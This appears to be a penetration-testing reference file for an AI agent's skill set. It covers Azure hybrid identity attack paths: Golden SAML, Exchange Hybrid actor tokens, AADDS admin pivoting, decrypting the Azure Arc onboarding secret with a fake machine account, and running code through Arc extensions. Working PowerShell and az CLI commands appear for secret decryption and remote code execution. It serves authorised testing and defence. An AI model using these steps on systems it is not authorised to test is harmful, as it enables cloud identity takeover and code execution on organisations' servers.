# Cloud Azure — ADFS, Exchange Hybrid, AADDS & Arc

Sync, PTA, Seamless SSO & Cloud Kerberos Trust → `references/hybrid-sync-auth-paths.md`; PRT, cookies,
certificates, cached tokens → `references/endpoint-tokens-prt.md`.

## Federation (ADFS)

Federation puts authentication entirely on-prem (AD FS or a third-party
IdP signs a SAML assertion, Entra ID trusts it). The high-impact attack
here is **Golden SAML** — forging a SAML response with a stolen AD FS
token-signing certificate to impersonate any federated user, surviving
password changes and unaffected by MFA since the forged assertion never
goes through real authentication at all. The full ADFS-side exploitation
detail (extracting the token-signing certificate,
`shimit`/ADFSpoof/WhiskeySAML tooling) is in `ad-methodology`
(`skill_ref('ad-methodology', 'trusts')`). The
Entra-ID-side detail: once you hold the signing
certificate, `Export-AADIntADFSSigningCertificate` plus
`Open-AADIntOffice365Portal` (AADInternals) impersonates a user directly
against Entra ID using their ImmutableID, including fabricating a
plausible ImmutableID for a cloud-only user who was never federated at
all.

## Exchange Hybrid impersonation (ACS actor tokens)

Legacy Exchange Hybrid deployments shared a single Entra application
identity between on-prem Exchange and Exchange Online. Compromising the
on-prem Exchange server and extracting its hybrid certificate private key
allowed obtaining an ACS "actor token" (`trustedfordelegation=true`)
embeddable in a second, unsigned token naming an arbitrary target user —
a long-lived (~24h), hard-to-revoke impersonation primitive across
Exchange Online/SharePoint/OneDrive. A cross-tenant variant, Actor tokens
accepted by the Azure AD Graph API for any tenant, was fixed in July 2025,
and Actor tokens for that API are blocked for service-principal
credentials: not a testable takeover.
What it leaves: a user's `puid` (`netid`) is in their tokens and in B2B
guest objects' `alternativeSecurityIds`, so one identity correlates across
tenants. What can still matter: any tenant
still running an old/incomplete hybrid config with the shared
service-principal trust intact remains exposed to the Exchange/SharePoint
impersonation impact, and the federation-configuration-write angle
(Exchange tokens could modify federated-domain trust
settings, including which token-signing certs are accepted) may still be
live depending on migration state. Detection signal: audit events where
the authenticated principal doesn't match the acting-as identity.

## Azure AD Domain Services

A managed AD deployment Entra ID can generate.
**`AAD DC Administrators`** group members get local admin on every
domain-joined VM (not the DCs themselves, which Microsoft manages) via a
GPO, plus membership in `Group Policy Creator Owners` and `DnsAdmins` —
though the DnsAdmins-to-DC-compromise trick is patched
in this managed context. Entra→this-AD pivoting is direct: add a
controlled user to `AAD DC Administrators`, RDP into any domain-joined VM.
The reverse (this-AD→Entra) is harder since nothing here syncs back to
Entra ID by design — check domain-joined VMs' managed-identity
permissions instead, and crack whatever local AD passwords you can dump.

## Azure Arc GPO-deployment credential exposure

Onboarding on-prem servers into Azure Arc via Group Policy stages a
service-principal secret on a network share, DPAPI-NG-encrypted so only
the Domain Computers/Domain Controllers security groups can decrypt it.
Any attacker who can obtain or create a domain computer account —
trivial with a positive `MachineAccountQuota`, see `ad-methodology` (`skill_ref('ad-methodology', 'credential-access')`)
— qualifies as "Domain Computers" and can decrypt it directly:

```powershell
New-MachineAccount -MachineAccount fake01 -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force)
runas /user:fake01$ /netonly powershell
# with the machine account's TGT in memory:
Import-Module .\AzureArcDeployment.psm1
[DpapiNgUtil]::UnprotectBase64((Get-Content "<share>\AzureArcDeploy\encryptedServicePrincipalSecret"))
```

The decrypted secret, plus `ArcInfo.json` on the same share (tenant ID,
service-principal client ID, resource group), is enough to authenticate
to Azure as the Arc onboarding service principal — an AD foothold turning
directly into a cloud one.

## Azure Arc — extension & run-command execution on Arc-enabled servers

An Arc-enabled server is an ARM resource
(`Microsoft.HybridCompute/machines/<name>`): anyone holding
**`Microsoft.HybridCompute/machines/extensions/write`** (Azure Connected
Machine Resource Administrator/Contributor on the machine or its resource
group) or **`.../machines/runCommands/write`** can push a VM extension or run
command that executes as root/SYSTEM on the on-prem box — cloud RBAC turning
directly into on-prem code execution:

```bash
az connectedmachine list -g <rg>                                   # enumerate Arc-enabled servers
az connectedmachine extension list --resource-group <rg> --machine-name <name>   # existing extensions first (settings often hold creds/scripts)
az connectedmachine extension create --resource-group <rg> --machine-name <name> \
  --name customScript --publisher Microsoft.Azure.Extensions --type CustomScript \
  --location <loc> --settings '{"commandToExecute":"..."}'          # Linux; Windows: publisher Microsoft.Compute, type CustomScriptExtension
az connectedmachine run-command create --resource-group <rg> --machine-name <name> \
  --script 'id; hostname' --name privesc                             # Run Command; output via run-command show / list
# ARM REST equivalent: PUT /subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.HybridCompute/machines/<name>/extensions/<ext>?api-version=2024-07-15-preview
```

Bounded validation: **Arc-enabled test servers you own only**; record
extension settings before/after and remove what you add
(`az connectedmachine extension delete`, `az connectedmachine run-command delete`).

## Miscellaneous pivot primitives

**Forcing Entra→AD sync of an admin account.** If password/attribute
writeback lets you control an on-prem AD user's attributes, setting its
`ProxyAddress` to match an Entra ID admin's UPN (`SMTP:admin@domain.
onmicrosoft.com`) can force that cloud admin identity to sync down into
AD — useful if you separately learn or reset its password. Entra ID
blocks syncing actual admin accounts this way, and it doesn't touch MFA,
but it's a cheap check on older tenants.

## Next steps

- PRT, cookies and cached tokens on a compromised endpoint → `references/endpoint-tokens-prt.md`
- Full ADFS/Golden SAML detail → `ad-methodology` `skill_ref('ad-methodology', 'trusts')`
- NTLM/Kerberos relay + coercion this builds on → `ad-methodology` `skill_ref('ad-methodology', 'relay-lateral-movement')`
- Golden/silver ticket forging (on-prem analog of PRT-forging/AZUREADSSOACC$) → `ad-methodology` `skill_ref('ad-methodology', 'persistence')`
- M365 workloads reachable from a tenant-admin token (mail/files/chat/Purview) → `references/m365.md`
- NTDS/DCSync (dumping `MSOL_*`/`provAgentgMSA`/`AZUREADSSOACC$`), MAQ for Arc GPO → `ad-methodology` `skill_ref('ad-methodology', 'credential-access')`
